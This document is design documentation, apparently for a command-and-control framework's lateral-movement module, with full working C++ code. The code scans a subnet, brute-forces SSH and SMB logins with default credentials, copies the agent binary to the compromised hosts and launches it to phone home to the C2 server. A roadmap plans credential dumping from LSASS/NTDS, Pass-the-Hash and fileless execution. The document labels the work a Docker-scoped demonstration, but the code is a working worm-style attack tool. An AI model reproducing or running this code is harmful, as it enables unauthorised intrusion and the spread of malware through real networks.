# Network Propagation

## 1. Overview

The propagation subsystem implements SSH/SMB-based lateral movement across a target subnet. It is activated via the `PROPAGATE` (0x0106) opcode from the server and operates as three ordered commands within the `Propagator` class (`client/src/Propagator.cpp`).

### Architecture

```
Server ──PROPAGATE [cmd, target]──→ Agent
                                      │
                                Propagator::execute()
                                      │
                          ┌───────────┼───────────┐
                          ▼           ▼           ▼
                       SCAN(0)     BRUTE(1)    DEPLOY(2)
                          │           │           │
                          ▼           ▼           ▼
                     arp-scan    sshpass +    SCP binary +
                     nmap -sn    smbclient    SSH execute
                       ping      credential     nohup
                                  guessing
                          │           │           │
                          └───────────┼───────────┘
                                      ▼
                          PROPAGATE_RES [success, output]
```

---

## 2. Command Enum

```cpp
enum class Command : uint8_t {
    SCAN   = 0,   // Network discovery
    BRUTE  = 1,   // Credential guessing
    DEPLOY = 2    // Agent deployment
};
```

---

## 3. Execute Method

The C2 endpoint is passed from the agent's own connection state so deployed
agents phone home to the **real** server (fix B.4.1 — previously hardcoded to
`127.0.0.1`, which pointed back at the target itself).

```cpp
Result Propagator::execute(Command cmd, const std::string& target,
                           const std::string& c2_ip, uint16_t c2_port) {
    switch (cmd) {
        case Command::SCAN:   return scan();
        case Command::BRUTE:  return brute(target);
        case Command::DEPLOY: return deploy(target, c2_ip, c2_port);
    }
    return {false, "Unknown command"};
}
```

The caller (`Agent::handlePropagation`) supplies `m_server_ip`/`m_server_port`.

### Result Structure

```cpp
struct Result {
    bool success;
    std::string output;
};
```

The result is serialized into `PROPAGATE_RES`:

```cpp
// Agent::handlePropagation builds:
//   [success:1][output_len:2][output:output_len]
std::vector<uint8_t> payload;
payload.push_back(result.success ? 1 : 0);
uint16_t out_len = static_cast<uint16_t>(std::min(result.output.size(), 65535));
payload.push_back((out_len >> 8) & 0xFF);
payload.push_back(out_len & 0xFF);
payload.insert(payload.end(), result.output.begin(), result.output.begin() + out_len);
m_transport.sendPacket(PROPAGATE_RES, std::string(payload.begin(), payload.end()));
```

---

## 4. SCAN (Command 0) — Network Discovery

```cpp
Result Propagator::scan() {
    ShellExecutor shell;
    std::stringstream output;

    // ARP scan on Docker subnet using standard system tools
    std::string cmd = "arp-scan " + std::string(DEFAULT_SUBNET) + " 2>/dev/null || "
                      "nmap -sn " + std::string(DEFAULT_SUBNET) + " 2>/dev/null || "
                      "ping -c 1 -W 1 172.17.0.1 2>/dev/null; "
                      "echo '---'; "
                      "arp -a 2>/dev/null || arp 2>/dev/null || true";

    ShellExecutor::Result result = shell.execute(cmd);

    // Port scan common ports on discovered hosts
    std::string port_scan = "for ip in $(arp -a 2>/dev/null | awk '{print $2}' | tr -d '()' || "
                            "echo '172.17.0.1'); do "
                            "  for port in 22 445; do "
                            "    nc -z -w 1 \"$ip\" \"$port\" 2>/dev/null && "
                            "    echo \"$ip:$port open\"; "
                            "  done; "
                            "done 2>/dev/null || true";

    ShellExecutor::Result ports = shell.execute(port_scan);

    output << result.output << "\n" << ports.output;
    return {result.success, output.str()};
}
```

> **B.4.2 (roadmap):** this shell-command discovery is the loudest possible method
> and will be replaced by native-API enumeration (`GetIpNetTable2` /
> `getifaddrs` + ARP).

---

## 5. BRUTE (Command 1) — Credential Guessing

```cpp
Result Propagator::brute(const std::string& target) {
    ShellExecutor shell;
    std::stringstream output;

    // Hardcoded credential pairs for demonstration
    const std::vector<std::pair<std::string, std::string>> creds = {
        {"root", "root"}, {"root", "admin"},
        {"admin", "admin"}, {"admin", "password"},
        {"user", "user"}, {"test", "test"},
    };

    for (const auto& [user, pass] : creds) {
        // SSH brute
        {
            std::string cmd = "SSHPASS=" + pass + " sshpass -e ssh " + kSshOptions +
                              "3 " + user + "@" + target +
                              " 'id' 2>/dev/null";
            ShellExecutor::Result r = shell.execute(cmd);
            if (r.success) {
                output << "[SSH] " << user << ":" << pass << " @ " << target
                       << " — SUCCESS\n" << r.output << "\n";
                return {true, output.str()};
            }
        }

        // SMB brute
        {
            std::string cmd = "smbclient -L //" + target +
                              " -U " + user + "%" + pass +
                              " -N -t 3 2>/dev/null";
            ShellExecutor::Result r = shell.execute(cmd);
            if (r.success && r.output.find("NT_STATUS") == std::string::npos) {
                output << "[SMB] " << user << ":" << pass << " @ " << target
                       << " — SUCCESS\n" << r.output << "\n";
                return {true, output.str()};
            }
        }
    }

    output << "No valid credentials found for " << target;
    return {false, output.str()};
}
```

> **B.4.5/6 (roadmap):** the 6 hardcoded pairs will be replaced by credential
> dumping (LSASS/SAM/NTDS.dit) plus Pass-the-Hash / Pass-the-Ticket reuse.


---

## 6. DEPLOY (Command 2) — Agent Deployment

```cpp
Result Propagator::deploy(const std::string& target,
                          const std::string& c2_ip, uint16_t c2_port) {
    ShellExecutor shell;
    std::stringstream output;

    // Discover SSH credentials first
    Result brute_result = brute(target);
    if (!brute_result.success) {
        output << "Deploy failed: no credentials for " << target << "\n";
        return {false, output.str()};
    }

    // Extract user:pass from brute output
    // Format: [SSH] user:pass @ target — SUCCESS
    std::string brute_out = brute_result.output;
    auto ssh_marker = brute_out.find("[SSH]");
    if (ssh_marker == std::string::npos) {
        output << "Deploy failed: no SSH credential found\n";
        return {false, output.str()};
    }
    auto colon = brute_out.find(':', ssh_marker + 5);
    auto space = brute_out.find(' ', colon + 1);
    std::string user = brute_out.substr(ssh_marker + 5, colon - ssh_marker - 5);
    std::string pass = brute_out.substr(colon + 1, space - colon - 1);

    // Upload agent via SCP
    std::string scp_cmd = "SSHPASS=" + pass + " sshpass -e scp " + kSshOptions +
                          "10 \"" + self_path + "\" " + user + "@" + target +
                          ":" + kRemoteAgentPath + " 2>/dev/null";
    ShellExecutor::Result r = shell.execute(scp_cmd);
    output << "[SCP] " << (r.success ? "OK" : "FAILED") << "\n";
    if (!r.success) {
        return {false, output.str()};
    }

    // Execute remotely: chmod + launch with the REAL C2 endpoint (B.4.1)
    std::string cmd = buildRemoteExecCmd(user, pass, target,
                                         kRemoteAgentPath, c2_ip, c2_port);
    ShellExecutor::Result exec = shell.execute(cmd);
    output << "[SSH_EXEC] " << (exec.success ? "OK" : "FAILED") << "\n";
    return {exec.success, output.str()};
}

// Pure string builder — unit-testable without spawning SSH/SCP.
std::string Propagator::buildRemoteExecCmd(const std::string& user,
                                           const std::string& pass,
                                           const std::string& target,
                                           const std::string& remote_path,
                                           const std::string& c2_ip,
                                           uint16_t c2_port) {
    return "SSHPASS=" + pass + " sshpass -e ssh " + kSshOptions +
           "10 " + user + "@" + target +
           " 'chmod +x " + remote_path + " && nohup " + remote_path + " " +
           c2_ip + " " + std::to_string(c2_port) + " >/dev/null 2>&1 &' 2>/dev/null";
}
```

> **B.4.3 (roadmap):** SCP+SSH with a file on disk will be replaced by fileless
> LOTL execution (WMI `Win32_Process::Create` / WinRM on Windows, SSH `exec`
> piped to `bash -s` on Linux).


---

## 7. Server-Side UI

The `PropagationPanel` (`server/src/ui/components/PropagationPanel.cpp`) provides three buttons per target input:

```
┌─────────────────────────────────────┐
│  NETWORK PROPAGATION                │
│                                     │
│  Target: [____________________]     │
│                                     │
│  [SCAN] [BRUTE] [DEPLOY]           │
│                                     │
│  ─── Results ───────────────────── │
│  [192.168.1.1] SCAN requested       │
│  [192.168.1.1] Alive hosts: 3      │
│  [192.168.1.5] SSH success: root:x  │
│  [192.168.1.5] Deployed successfully│
└─────────────────────────────────────┘
```

Each button calls the corresponding server command:

```cpp
connect(m_propagationPanel, &PropagationPanel::scanRequested, this, [this](const QString& target) {
    QString ip = getSelectedAgentIp();
    m_server->sendPropagationCommand(ip, 0, target);  // SCAN
});

connect(m_propagationPanel, &PropagationPanel::bruteRequested, this, [this](const QString& target) {
    QString ip = getSelectedAgentIp();
    m_server->sendPropagationCommand(ip, 1, target);  // BRUTE
});

connect(m_propagationPanel, &PropagationPanel::deployRequested, this, [this](const QString& target) {
    QString ip = getSelectedAgentIp();
    m_server->sendPropagationCommand(ip, 2, target);  // DEPLOY
});
```

---

## 8. Safety Constraints

- **Default subnet**: `172.17.0.0/16` (Docker bridge) — minimizes risk of reaching real-world hosts
- **No auto-propagation**: Deployment is always operator-initiated via the UI
- **Credential scope**: Only 6 common default credential pairs — no dictionary or brute-force of real passwords
- **SSH host key checking**: Disabled (`StrictHostKeyChecking=no`) to accept any host key
